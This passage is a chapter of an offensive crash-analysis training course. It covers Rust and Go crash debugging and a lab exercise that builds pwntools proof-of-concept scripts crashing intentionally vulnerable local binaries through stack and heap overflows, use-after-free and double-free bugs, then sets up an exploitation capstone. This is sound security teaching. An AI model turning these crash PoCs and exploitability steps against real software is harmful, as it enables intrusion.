# offensive-crash-analysis (continued - part 27)

```bash
# Common crash: Rust calls C library that corrupts memory
# ASAN helps identify boundary:

# Build C library with ASAN
clang -fsanitize=address -g -c library.c -o library.o

# Build Rust with ASAN
RUSTFLAGS="-Zsanitizer=address -Clink-arg=-fsanitize=address" \
    cargo +nightly build

# Crash report shows which side caused corruption
```

**Rust PoC Template** (for Rust targets with unsafe code):

```python
#!/usr/bin/env python3
"""PoC for Rust program with unsafe code vulnerability"""
from pwn import *
import os

# Adjust path to your Rust binary
TARGET = "./target/release/vulnerable_rust"

def create_rust_poc():
    # Rust programs often use different calling conventions
    # Focus on triggering the unsafe block or FFI boundary

    payload = b""
    payload += b"A" * 128  # Overflow in unsafe block

    return payload

def test_crash():
    if not os.path.exists(TARGET):
        log.error(f"Target not found: {TARGET}")
        return False

    p = process([TARGET])
    p.send(create_rust_poc())

    try:
        p.wait(timeout=2)
    except:
        pass

    if p.returncode and p.returncode < 0:
        log.success("Crash triggered!")
        return True
    return False

if __name__ == "__main__":
    test_crash()
```

#### Go Crash Analysis and PoC

**Go Panic Traces**:

```bash
# Go automatically prints stack traces on panic
./go_program

# Example output:
# panic: runtime error: index out of range [5] with length 3
#
# goroutine 1 [running]:
# main.vulnerableFunction(...)
#         /path/to/main.go:15
# main.main()
#         /path/to/main.go:25 +0x45

# For more detail, set GOTRACEBACK
GOTRACEBACK=all ./go_program      # All goroutines
GOTRACEBACK=crash ./go_program    # Crash with core dump
```

**Go Race Detector** (similar to TSAN):

```bash
# Build with race detector
go build -race -o program_race ./...

# Run - detects data races
./program_race

# Example race detection output:
# ==================
# WARNING: DATA RACE
# Write at 0x00c0000a0000 by goroutine 7:
#   main.worker()
#       /path/to/main.go:20 +0x45
#
# Previous read at 0x00c0000a0000 by goroutine 6:
#   main.worker()
#       /path/to/main.go:18 +0x38
# ==================
```

**Debugging Go with Delve**:

```bash
# Install delve
go install github.com/go-delve/delve/cmd/dlv@latest

# Debug binary
dlv exec ./program

# Or debug test
dlv test ./...

# Common commands:
(dlv) break main.vulnerableFunction
(dlv) continue
(dlv) print variableName
(dlv) goroutines           # List all goroutines
(dlv) goroutine 5         # Switch to goroutine 5
(dlv) stack               # Current goroutine stack
```

**Go CGo Crashes** (Go calling C):

```bash
# CGo crashes can be tricky - Go runtime may obscure C crashes

# Enable CGo debug mode
GODEBUG=cgocheck=2 ./program

# For ASAN with CGo:
CGO_CFLAGS="-fsanitize=address" \
CGO_LDFLAGS="-fsanitize=address" \
go build -o program ./...
```

#### Crash Analysis Comparison

| Aspect                       | Rust                    | Go                      | C/C++                 |
| ---------------------------- | ----------------------- | ----------------------- | --------------------- |
| **Memory bugs in safe code** | Panic (not exploitable) | Panic (not exploitable) | Crash (exploitable)   |
| **Unsafe/CGo crashes**       | ASAN-detectable         | ASAN via CGo            | ASAN native           |
| **Race conditions**          | Compiler prevents most  | Race detector           | TSAN required         |
| **Backtrace quality**        | Excellent (DWARF)       | Good (Go symbols)       | Varies (need symbols) |
| **Debugger**                 | rust-gdb/lldb           | Delve                   | GDB/LLDB              |
| **Core dump analysis**       | Standard tools          | `go tool pprof`         | crash/GDB             |

### Practical Exercise

**Task**: Convert minimized crashes from Day 5 to reliable PoC scripts

**Setup**:

```bash
cd ~/crash_analysis_lab
source .venv/bin/activate

# Verify binaries exist
ls -la vuln_no_protect vuln_asan

# Create output directory for PoCs
mkdir -p pocs
```

**Step 1: Create Crash Inputs for Each Vulnerability Type**:

```bash
cd ~/crash_analysis_lab

# Stack overflow (test case 1)
python3 -c "print('A'*200)" > crashes/stack_overflow.txt

# Heap overflow (test case 2)
python3 -c "print('B'*100)" > crashes/heap_overflow.txt

# UAF and double-free don't need payload files (triggered by test case number alone)
```

**Step 2: Run Automated Pipeline**:

```bash
cd ~/crash_analysis_lab
source .venv/bin/activate

# Generate PoC for stack overflow
python3 crash_to_poc.py crashes/stack_overflow.txt --test-case 1 --output-dir pocs/

# Generate PoC for heap overflow
python3 crash_to_poc.py crashes/heap_overflow.txt --test-case 2 --output-dir pocs/

# Check generated files
ls -la pocs/
```

**Step 3: Create Manual PoCs for UAF and Double-Free**:

Since UAF and double-free are triggered by test case number alone (no payload needed), create simple PoCs.

> [!WARNING] **UAF requires ASAN build!**
> The UAF vulnerability (test case 3) does NOT crash with `vuln_no_protect` — the memory is silently corrupted but execution continues.
> Always use `vuln_asan` for reliable UAF detection.

```python
#!/usr/bin/env python3
"""
PoC for Use-After-Free in vulnerable_suite.c (Test Case 3)

IMPORTANT: UAF is SILENT without AddressSanitizer!
Use vuln_asan build for reliable crash.
"""
from pwn import *
import os

LAB_DIR = os.path.expanduser("~/crash_analysis_lab")
# UAF requires ASAN to reliably detect!
TARGET = os.path.join(LAB_DIR, "vuln_asan")

def test_uaf():
    os.chdir(LAB_DIR)
    log.info("Testing UAF (test case 3) with ASAN build...")

    p = process([TARGET, "3"])
    p.wait(timeout=2)

    if p.returncode and p.returncode != 0:
        log.success(f"UAF detected! (exit code {p.returncode})")
        return True
    else:
        log.warning("No crash - verify ASAN build is used")
        return False

if __name__ == "__main__":
    test_uaf()
```

Save as `pocs/uaf_poc.py` and create similar for double-free (test case 4) and NULL deref (test case 5).

**Step 4: Test All PoCs**:

```bash
cd ~/crash_analysis_lab
source .venv/bin/activate

echo "=== Testing all PoCs ==="

for poc in pocs/*_poc.py; do
    echo ""
    echo "Testing $(basename $poc)..."
    python3 $poc || echo "FAILED: $poc"
done
#=== Testing all PoCs ===

#Testing heap_crash_poc.py...
#[*] Testing PoC...
#[+] Starting local process '/home/dev/crash_analysis_lab/vuln_asan': pid 17008
#[*] Process '/home/dev/crash_analysis_lab/vuln_asan' stopped with exit code 1 (pid 17008)
#[+] Crash confirmed! (ASAN exit code 1)

#Testing heap_overflow_poc.py...
#[*] Testing PoC...
#[+] Starting local process '/home/dev/crash_analysis_lab/vuln_asan': pid 17015
#[*] Process '/home/dev/crash_analysis_lab/vuln_asan' stopped with exit code 1 (pid 17015)
#[+] Crash confirmed! (ASAN exit code 1)

#Testing stack_crash_poc.py...
#[*] Testing PoC...
#[+] Starting local process '/home/dev/crash_analysis_lab/vuln_no_protect': pid 17022
#[*] Process '/home/dev/crash_analysis_lab/vuln_no_protect' stopped with exit code -11 (SIGSEGV) (pid #17022)
#[+] Crash confirmed! (SIGSEGV)

#Testing stack_overflow_poc.py...
#[*] Testing PoC...
#[+] Starting local process '/home/dev/crash_analysis_lab/vuln_no_protect': pid 17027
#[*] Process '/home/dev/crash_analysis_lab/vuln_no_protect' stopped with exit code -11 (SIGSEGV) (pid #17027)
#[+] Crash confirmed! (SIGSEGV)

#Testing uaf_poc.py...
#[*] Testing UAF (test case 3) with ASAN build...
#[+] Starting local process '/home/dev/crash_analysis_lab/vuln_asan': pid 17032
#[*] Process '/home/dev/crash_analysis_lab/vuln_asan' stopped with exit code 1 (pid 17032)
#[+] UAF detected! (exit code 1)

```

**Step 5: Test PoC Reliability**:

```bash
cd ~/crash_analysis_lab
source .venv/bin/activate

# Test stack overflow PoC reliability
python3 pocs/stack_overflow_poc.py --test

# Expected output:
# [*] Testing reliability (10 attempts)
# [+] Crash confirmed! (SIGSEGV)
# ... (10 times)
# [*] Crash rate: 10/10 (100.0%)
```

**Expected Results**:

| Vulnerability  | Test Case | PoC File                | Reliability | Notes                     |
| -------------- | --------- | ----------------------- | ----------- | ------------------------- |
| Stack Overflow | 1         | `stack_overflow_poc.py` | 100%        | Crashes with/without ASAN |
| Heap Overflow  | 2         | `heap_overflow_poc.py`  | 100% (ASAN) | **Silent without ASAN!**  |
| Use-After-Free | 3         | `uaf_poc.py`            | 100% (ASAN) | **Silent without ASAN!**  |
| Double-Free    | 4         | `double_free_poc.py`    | 100%        | Crashes with/without ASAN |
| NULL Deref     | 5         | `null_deref_poc.py`     | 100%        | Crashes with/without ASAN |

> [!WARNING] **Critical: ASAN Required for Heap Bugs**
> Heap overflow and UAF vulnerabilities do **not crash** without AddressSanitizer!
> Always test with `vuln_asan` build to detect these bug types.

**Success Criteria**:

- PoC generated for each of the 5 vulnerability types in vulnerable_suite.c
- Each PoC crashes target reliably (use ASAN build for heap overflow and UAF)
- Code is documented with vulnerability type and test case number
- Scripts can be run independently from ~/crash_analysis_lab
- Pipeline runs end-to-end without manual intervention

### Key Takeaways

1. **Reliable PoCs are essential**: Foundation for exploit development and reporting
2. **Automation enables scale**: Manual PoC creation doesn't scale past a few bugs
3. **Testing is critical**: Verify PoC reliability before sharing
4. **Documentation matters**: Clear comments make PoCs useful for others
5. **Python + pwntools is powerful**: Standard toolset for security research
6. **Panics ≠ Vulnerabilities**: Safe Rust/Go panics are DoS at worst
7. **Unsafe code is the attack surface**: Focus analysis on `unsafe` blocks and FFI boundaries
8. **Race conditions matter**: Go's race detector catches what safe code analysis misses
9. **FFI boundaries need ASAN**: Sanitize both sides of language boundaries
10. **Tooling exists**: Use rust-gdb, Delve—don't force C/C++ tools

### Discussion Questions

1. What are the ethical considerations when publishing PoC code?
2. How does PoC reliability (e.g., 10/10 crash rate) affect vulnerability severity assessment?
3. What pwntools features (p32/p64, tubes, ELF parsing) are most useful for PoC development?
4. How can automated crash→minimize→PoC pipelines be integrated into continuous fuzzing workflows?

## Capstone Project - The Crash Analysis Pipeline

- **Goal**: Apply the week's techniques to process a batch of crashes into actionable vulnerability reports and reliable PoCs.
- **Activities**:
  - **Triage**: Deduplicate crashes from the vulnerable_suite and vuln_http_server targets.
  - **Analysis**: Perform root cause analysis on the unique crashes.
  - **Exploitability**: Determine which crashes are weaponizable.
  - **PoC**: Develop stable Python PoCs for the critical bugs.
  - **Reporting**: Deliver a professional crash analysis report.

### Capstone Scenario

You are a security researcher who has completed fuzzing sessions on the lab targets from this week. You have crashes from:

- `vulnerable_suite.c` (test cases 1-5)
- `vuln_http_server.c` (network-accessible)

Your manager wants a report identifying:

1. How many _actual_ unique bugs exist?
2. Which ones are remotely exploitable?
3. Proof-of-concept scripts for the highest severity issues.

### Lab Setup for Capstone

**vulnerable_suite_rop.c** - Enhanced version with embedded ROP gadgets for exploitation exercises:
